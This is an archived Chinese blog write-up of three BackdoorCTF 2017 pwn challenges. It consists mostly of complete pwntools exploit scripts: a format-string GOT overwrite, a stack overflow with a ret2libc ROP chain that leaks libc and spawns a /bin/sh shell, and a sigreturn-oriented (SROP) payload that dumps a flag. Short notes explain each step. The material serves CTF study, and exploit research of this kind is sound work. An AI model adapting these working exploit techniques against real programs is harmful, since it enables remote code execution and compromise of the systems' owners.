---
title: BackdoorCTF 2017 Pwn Writeup // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2017-backdoor-CTF-Pwn.html
published_at: '2017-09-28'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Know it then hack it!
license: 版权归原作者所有
content_hash: sha256:d20a0987a76158ec5d46b479b5c095bbff4fc1482fe6cca44067c6971594f2fa
---

> **原文标题**：BackdoorCTF 2017 Pwn Writeup // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2017-backdoor-CTF-Pwn.html>
> **发布日期**：2017-09-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20170929

BABY-0x41414141

eaysy fmt vul

```python
#!/usr/bin/env python
# coding=utf-8
from pwn import *
context.clear(arch = 'i386')
#context.log_level = 'debug'
#io = remote('163.172.176.29', 9035)
io = process('./32_new')

#print io.recvline()
print io.recvuntil('Hello baby pwner, whats your name?\n')
payload = fmtstr_payload(72/4+60, {0x804a034:0x0804870b},numbwritten=72,write_size = 'byte')

raw_input('pause')

io.sendline('aa'+payload)

print io.recvall(timeout = 2)

io.close()
```

## JUST-DO-IT

```bash
pwndbg> checksec
[*] '/home/swing/Desktop/CTF-Pwn/backdoor/justdoit/32_chal.dms'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
```

IDA：
[![](./images/01.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2017-backdoodr-just-do-it-01.jpg)
栈溢出：

尝试覆盖eip

```python
"A"*0x64+"BBBB"+"CCCC"+"DDDD"
```

[![](./images/02.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2017-backdoor-ctf-just-do-it-02.jpg)
所以当我们当输入为 112 + 4的时候能覆盖eip，我们就能控制程序跳转

### exploit 编写

因为题目开启了NX，所以思路是构造leak，去泄漏计算libc地址，然后计算system 地址，构造rop

#### ropchain

```python
ropchain = "A"*112
ropchain += p32(write_plt)
ropchain += p32(main_addr)
ropchain += p32(1)
ropchain += p32(read_got)
ropchain += p32(4)
```

但是 最后我发现我得到远程一直断，然后发现他给的libc有问题

[![](./images/03.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/2017-backdoor-ctf-just-do-it-03.jpg)

第二次栈溢出的时候重新计算 距离eip的距离

```bash
payload = "A"*104
payload += p32(system_addr)
```

将会覆盖eip为system地址
所以第二段payload构造为：

```python
payload = "A"*104
payload += p32(system_addr)
payload += "BBBB"
payload += p32(binsh_addr)
```

完整exp：

```python
#!/usr/bin/env python
# coding=utf-8
from pwn import *
ip = "163.172.176.29"
port = 9036

elf = ELF("./32_chal.dms")

write_plt = elf.plt['write']
printf_got = elf.got['printf']
read_got = elf.got['read']
main_addr =  0x804847d

if len(sys.argv) >1:
    debug = True
    local = True
else:
    debug = False
    local = True
if local:
    libc = ELF("/lib/i386-linux-gnu/libc.so.6")
    read_offset = libc.symbols['read']
    system_offset = libc.symbols['system']
    binsh_offset = next(libc.search("/bin/sh"))
else:
    libc = ELF("./libc.so.6")
    read_offset = 0xd4350
    system_offset = 0x3a940
    binsh_offset = 0x15900b

if debug:
    #io = process("./32_chal.dms",env = {"LD_PRELOAD":'./libc.so.6'})
    io = process("./32_chal.dms")
    pause()
else:
    io = remote(ip,port)
    context.log_level = 'debug'

ropchain = "A"*112
ropchain += p32(write_plt)
ropchain += p32(main_addr)
ropchain += p32(1)
ropchain += p32(read_got)
ropchain += p32(4)

io.recv()

io.sendline(ropchain)

read_addr = u32(io.recv(4))
log.info("read_addr: 0x%x" % read_addr)
libc_base = read_addr - read_offset
system_addr = libc_base + system_offset
binsh_addr = libc_base + binsh_offset

#log.info("system_offset:0x%x" % libc.symbols["system"])
#log.info("binsh_offset: 0x%x" % next(libc.search("/bin/sh\x00")))
log.info("system_addr: 0x%x" % system_addr)
log.info("binsh_addr: 0x%x" % binsh_addr)
gdb.attach(io,'''break *0x80484b9''')
pause()
payload = "A"*104
payload += p32(system_addr)
payload += "BBBB"
payload += p32(binsh_addr)
io.recv()
pause()
io.sendline(payload)
#io.recv()
io.interactive()
```

## FUNSIGNALS

[![](./images/04.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-backdoor-ctf-funsignals-01.jpg)syscall 先是调用read

但是没有ret 很干阿。。。

但是发现他调用了 sys_rt_sigreturn 卧槽 这不是srop吗…
[![](./images/05.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/17-backdoor-ctf-funsignals-02.jpg)
发现其实flag是写在bin程序里的

所以只要构造rop，调用writeup，将这个flag读出来就可以了。。。

```python
#!/usr/bin/env python
# coding=utf-8
from pwn import *

context.arch = "amd64"
context.log_level = 'debug'

frame = SigreturnFrame()
frame.rax = constants.SYS_write
frame.rdi = constants.STDOUT_FILENO
frame.rsi = 0x10000023 #flag string address
frame.rdx = 50 #read size
frame.rsp = 0xABADCAFE
frame.rip = 0x10000015 #syscall gadget

io = process("./player_bin.dms")
gdb.attach(io)
pause()
#io = remote("163.172.176.29", 9034)
io.send(str(frame))

pause()
io.interactive()
```

EOFCHECKSUM_OK
